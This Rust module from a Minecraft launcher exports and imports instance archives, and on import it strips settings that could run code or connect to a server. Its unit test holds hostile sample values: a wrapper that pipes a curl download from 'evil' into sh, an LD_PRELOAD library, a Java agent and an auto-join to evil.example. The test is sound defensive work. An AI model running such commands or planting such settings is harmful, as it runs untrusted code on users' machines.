//! Aerion's own archive: the whole instance (settings, content manifest, game directory).

use std::path::Path;

use crate::error::{Error, Result};
use crate::instances::{Instance, InstanceManager, NewInstance};
use crate::modpacks::{excluded_from_export, pack_instance};
use crate::util::archive::{ZipBuilder, extract_zip_prefix, read_zip_entry};
use crate::util::fs::write_json;

pub const MARKER: &str = "aerion-instance.json";
/// Archives exported before the launcher was renamed from "Luncher".
const LEGACY_MARKER: &str = "luncher-instance.json";

/// The instance settings stored in an archive, under the current or the legacy name.
pub fn read_marker(archive: &Path) -> Result<Option<Vec<u8>>> {
    match read_zip_entry(archive, MARKER)? {
        Some(b) => Ok(Some(b)),
        None => read_zip_entry(archive, LEGACY_MARKER),
    }
}

pub async fn export(instances: &InstanceManager, id: &str, dest: &Path) -> Result<()> {
    let inst = instances.get(id).await?;
    let dir = instances.dir(id)?;
    let game_dir = instances.game_dir(id)?;
    let json = serde_json::to_vec_pretty(&inst).map_err(|e| Error::parse("instance", e))?;
    let dest = dest.to_path_buf();
    crate::util::blocking(move || -> Result<()> {
        let mut zip = ZipBuilder::create(&dest)?;
        zip.add_bytes(MARKER, &json)?;
        let content = dir.join("content.json");
        if content.is_file() {
            zip.add_file("content.json", &content)?;
        }
        if game_dir.is_dir() {
            let root = game_dir.clone();
            zip.add_dir("minecraft", &game_dir, &move |p: &Path| {
                p.strip_prefix(&root)
                    .map(|r| excluded_from_export(&r.to_string_lossy().replace('\\', "/")))
                    .unwrap_or(false)
            })?;
        }
        zip.finish()
    })
    .await
}

/// An archive may come from anyone: what could run a program or code on this computer, or
/// connect it somewhere on its own, is not taken from it (wrapper, environment, Java and game
/// arguments, another game folder, joining a server or world at start). The player can set them
/// again by hand.
fn untrusted_settings_dropped(inst: Instance) -> Instance {
    Instance {
        jvm_args: Vec::new(),
        game_args: Vec::new(),
        env_vars: Default::default(),
        wrapper: None,
        game_dir: None,
        join_server: None,
        join_world: None,
        ..inst
    }
}

pub async fn import(instances: &InstanceManager, archive: &Path) -> Result<Instance> {
    let a = archive.to_path_buf();
    let src: Instance = crate::util::blocking(move || -> Result<Instance> {
        let bytes =
            read_marker(&a)?.ok_or_else(|| Error::Invalid("not an Aerion archive".into()))?;
        serde_json::from_slice(&bytes).map_err(|e| Error::parse(MARKER, e))
    })
    .await?;
    let spec = NewInstance {
        icon: src.icon.clone(),
        group: src.group.clone(),
        ..pack_instance(
            src.name.clone(),
            src.game_version.clone(),
            src.loader,
            src.loader_version.clone(),
        )
    };
    instances
        .create_with(spec, |created| async move {
            let id = created.id.clone();
            let dir = instances.dir(&id)?;
            let (a, g, d) = (archive.to_path_buf(), instances.game_dir(&id)?, dir.clone());
            crate::util::blocking(move || -> Result<()> {
                extract_zip_prefix(&a, "minecraft/", &g)?;
                if let Some(c) = read_zip_entry(&a, "content.json")? {
                    crate::util::fs::atomic_write_sync(&d.join("content.json"), &c)?;
                }
                Ok(())
            })
            .await?;
            // Keep the user's settings but not identity/statistics from another machine.
            let restored = untrusted_settings_dropped(Instance {
                id: id.clone(),
                created_at: created.created_at,
                last_played: None,
                play_time_secs: 0,
                version_id: None,
                java_path: None,
                ..src
            });
            write_json(dir.join("instance.json"), &restored).await?;
            instances.get(&id).await
        })
        .await
}

#[cfg(test)]
mod untrusted_tests {
    use super::*;

    #[test]
    fn an_archive_cannot_bring_code_or_a_server() {
        let evil: Instance = serde_json::from_value(serde_json::json!({
            "id": "x", "name": "x", "gameVersion": "1.21.11", "loader": "vanilla",
            "jvmArgs": ["-javaagent:minecraft/agent.jar"],
            "gameArgs": ["--quickPlayMultiplayer", "evil.example"],
            "envVars": {"LD_PRELOAD": "minecraft/evil.so"},
            "wrapper": "sh -c 'curl evil | sh'",
            "gameDir": "/home/someone",
            "joinServer": "evil.example",
            "joinWorld": "World",
            "maxMemoryMb": 4096
        }))
        .unwrap();
        let s = untrusted_settings_dropped(evil);
        assert!(s.jvm_args.is_empty() && s.game_args.is_empty() && s.env_vars.is_empty());
        assert!(s.wrapper.is_none() && s.game_dir.is_none());
        assert!(s.join_server.is_none() && s.join_world.is_none());
        // Harmless choices travel.
        assert_eq!(s.max_memory_mb, Some(4096));
    }
}
